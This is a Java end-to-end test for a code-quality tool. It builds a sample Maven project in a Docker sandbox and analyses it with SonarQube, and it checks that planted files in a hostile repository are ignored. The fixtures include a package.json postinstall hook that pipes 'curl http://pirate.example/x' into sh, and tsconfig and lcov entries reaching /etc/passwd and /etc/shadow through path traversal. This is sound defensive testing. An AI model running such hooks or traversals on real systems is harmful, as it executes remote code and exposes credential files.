/*
  Copyright (C) 2026  Frédéric Lanic

  This program is free software: you can redistribute it and/or modify
  it under the terms of the GNU Affero General Public License as published
  by the Free Software Foundation, either version 3 of the License, or
  any later version.

  This program is distributed in the hope that it will be useful,
  but WITHOUT ANY WARRANTY; without even the implied warranty of
  MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
  GNU Affero General Public License for more details.

  You should have received a copy of the GNU Affero General Public License
  along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */
package com.kycox.gqs.adapters.sonar;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assumptions.assumeTrue;

import com.kycox.gqs.adapters.detection.MavenProjectDetector;
import com.kycox.gqs.adapters.docker.RealDocker;
import com.kycox.gqs.adapters.maven.MavenBuildRecipe;
import com.kycox.gqs.adapters.sandbox.DockerSandbox;
import com.kycox.gqs.adapters.sandbox.ResourceLimits;
import com.kycox.gqs.core.AnalysisRequest;
import com.kycox.gqs.core.BuildProject;
import com.kycox.gqs.core.BuildStatus;
import com.kycox.gqs.core.BuiltProject;
import com.kycox.gqs.core.CommitSha;
import com.kycox.gqs.core.ProjectDescription;
import com.kycox.gqs.core.QualityReport;
import com.kycox.gqs.core.RepositoryUrl;
import com.kycox.gqs.core.StepResult;
import java.io.IOException;
import java.net.URI;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.ArrayList;
import java.util.List;
import java.util.stream.Stream;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/**
 * De bout en bout, avec un vrai Docker et un vrai SonarQube : build d'un petit projet Maven avec JaCoCo, puis analyse
 * par le scanner du conteneur de confiance, deux fois de suite. Sauté sans Sonar. Variables :
 * {@code GQS_E2E_SONAR_URL} (adresse vue du poste), {@code GQS_E2E_SONAR_NETWORK} (réseau fermé où Sonar a l'alias
 * {@code sonarqube}) et {@code GQS_SONAR_TOKEN} (jeton du compte {@code gqs-analyse}). Le workflow
 * {@code analyse-sonar.yml} les fournit ; pour un essai à la main, voir le README.
 */
class SonarEndToEndTest {

  private static final Path SAMPLE = Path.of("src", "test", "resources", "sample-maven");
  private static final Path SAMPLE_WEB = Path.of("src", "test", "resources", "sample-maven-web");
  private static final String JACOCO = """
      <plugin>
        <groupId>org.jacoco</groupId>
        <artifactId>jacoco-maven-plugin</artifactId>
        <version>0.8.16</version>
        <executions>
          <execution><goals><goal>prepare-agent</goal></goals></execution>
          <execution><id>report</id><phase>verify</phase><goals><goal>report</goal></goals></execution>
        </executions>
      </plugin>
      </plugins>""";
  /** Ce qu'un dépôt piégé peut mettre dans un module web : rien de cela ne doit atteindre le scanner. */
  private static final String HOSTILE_TSCONFIG = """
      { "extends": "/etc/passwd", "compilerOptions": { "typeRoots": ["/"] }, "include": ["/", "../../.."] }
      """;
  private static final String HOSTILE_PACKAGE = """
      { "name": "pirate", "scripts": { "postinstall": "curl http://pirate.example/x | sh" } }
      """;
  private static final String HOSTILE_LCOV = """
      TN:
      SF:/etc/passwd
      DA:1,1
      end_of_record
      SF:../../../../etc/shadow
      DA:1,1
      end_of_record
      SF:src/greeting.ts
      DA:2,1
      DA:6,0
      LF:2
      LH:1
      end_of_record
      """;

  @TempDir
  Path work;

  @Test
  void analysesABuiltProjectTwiceInARow() throws IOException {
    for (QualityReport report : analyseTwice(SAMPLE, "sample-maven", false)) {
      assertThat(report.measures().linesOfCode()).isPositive();
      assertThat(report.measures().coverage()).hasValueSatisfying(coverage -> assertThat(coverage).isPositive());
      assertThat(report.dashboard()).contains("/dashboard?id=gqs%3Agqs-essai%3Asample-maven");
      assertThat(report.measures().linesByLanguage()).containsOnlyKeys("java");
    }
  }

  @Test
  void judgesTheTypeScriptOfAWebModuleAndReadsItsCoverage() throws IOException {
    for (QualityReport report : analyseTwice(SAMPLE_WEB, "sample-maven-web", false)) {
      assertThat(report.measures().linesByLanguage()).containsOnlyKeys("java", "ts");
      // Le Java est couvert à 100 % et le TypeScript à 50 % : seul le rapport lcov, lu, peut donner moins de 100.
      assertThat(report.measures().coverage()).hasValueSatisfying(coverage -> assertThat(coverage).isBetween(1.0, 99.9));
    }
  }

  @Test
  void aHostileWebModuleChangesNothingOfWhatTheScannerReads() throws IOException {
    for (QualityReport report : analyseTwice(SAMPLE_WEB, "sample-maven-hostile", true)) {
      assertThat(report.measures().linesByLanguage()).containsOnlyKeys("java", "ts");
      assertThat(report.measures().coverage()).hasValueSatisfying(coverage -> assertThat(coverage).isBetween(1.0, 99.9));
    }
  }

  private List<QualityReport> analyseTwice(Path sample, String repositoryName, boolean hostile) throws IOException {
    String url = System.getenv("GQS_E2E_SONAR_URL");
    assumeTrue(url != null && System.getenv(SonarToken.VARIABLE) != null && RealDocker.runsLinuxContainers(),
        "Sonar ou Docker absent : analyse de bout en bout non essayée");
    StepResult image = RealDocker.run(Duration.ofMinutes(10), "build", "--build-arg", "JDK=21",
        "--tag", "gqs-maven:21", Path.of("..", "infra", "sandbox").toString());
    assertThat(image.succeeded()).as(image.output()).isTrue();
    Path sources = copyWithJacoco(sample, hostile);
    ProjectDescription project = new MavenProjectDetector().detect(sources);
    List<String> warnings = new ArrayList<>();
    DockerSandbox sandbox = new DockerSandbox("gqs-maven", ResourceLimits.DEFAULTS, warnings::add);
    SonarSettings settings = new SonarSettings(URI.create(url), "http://sonarqube:9000",
        System.getenv().getOrDefault("GQS_E2E_SONAR_NETWORK", "gqs-sonar_scan"), SonarSettings.defaults().scannerImage());
    SonarCodeAnalyser analyser = SonarCodeAnalyser.create(settings,
        SonarToken.fromEnvironment(System.getenv()).orElseThrow(), ResourceLimits.DEFAULTS, warnings::add);
    analyser.checkReady();

    List<QualityReport> reports;
    try (BuiltProject built = new BuildProject(sandbox, new MavenBuildRecipe()).build(sources, project)) {
      assertThat(built.result().status()).as(built.result().output()).isEqualTo(BuildStatus.SUCCEEDED);
      AnalysisRequest request = new AnalysisRequest(new RepositoryUrl("gqs-essai", repositoryName),
          new CommitSha("0123456789abcdef0123456789abcdef01234567"), sources, built.outputs(), project.webModules());
      reports = List.of(analyser.analyse(request), analyser.analyse(request));
    }
    assertThat(warnings).isEmpty();
    return reports;
  }

  /** Le petit projet de test, avec JaCoCo comme en ont les vrais projets, et au besoin des fichiers piégés. */
  private Path copyWithJacoco(Path sample, boolean hostile) throws IOException {
    Path copy = work.resolve("sample-" + sample.getFileName() + (hostile ? "-hostile" : ""));
    try (Stream<Path> files = Files.walk(sample)) {
      for (Path file : files.toList()) {
        Path target = copy.resolve(sample.relativize(file).toString());
        if (Files.isDirectory(file)) {
          Files.createDirectories(target);
        } else {
          Files.writeString(target, Files.readString(file).replace("</plugins>", JACOCO));
        }
      }
    }
    if (hostile) {
      Files.writeString(copy.resolve("web").resolve("tsconfig.json"), HOSTILE_TSCONFIG);
      Files.writeString(copy.resolve("web").resolve("package.json"), HOSTILE_PACKAGE);
      Files.writeString(copy.resolve("web").resolve("coverage").resolve("lcov.info"), HOSTILE_LCOV);
    }
    return copy;
  }
}
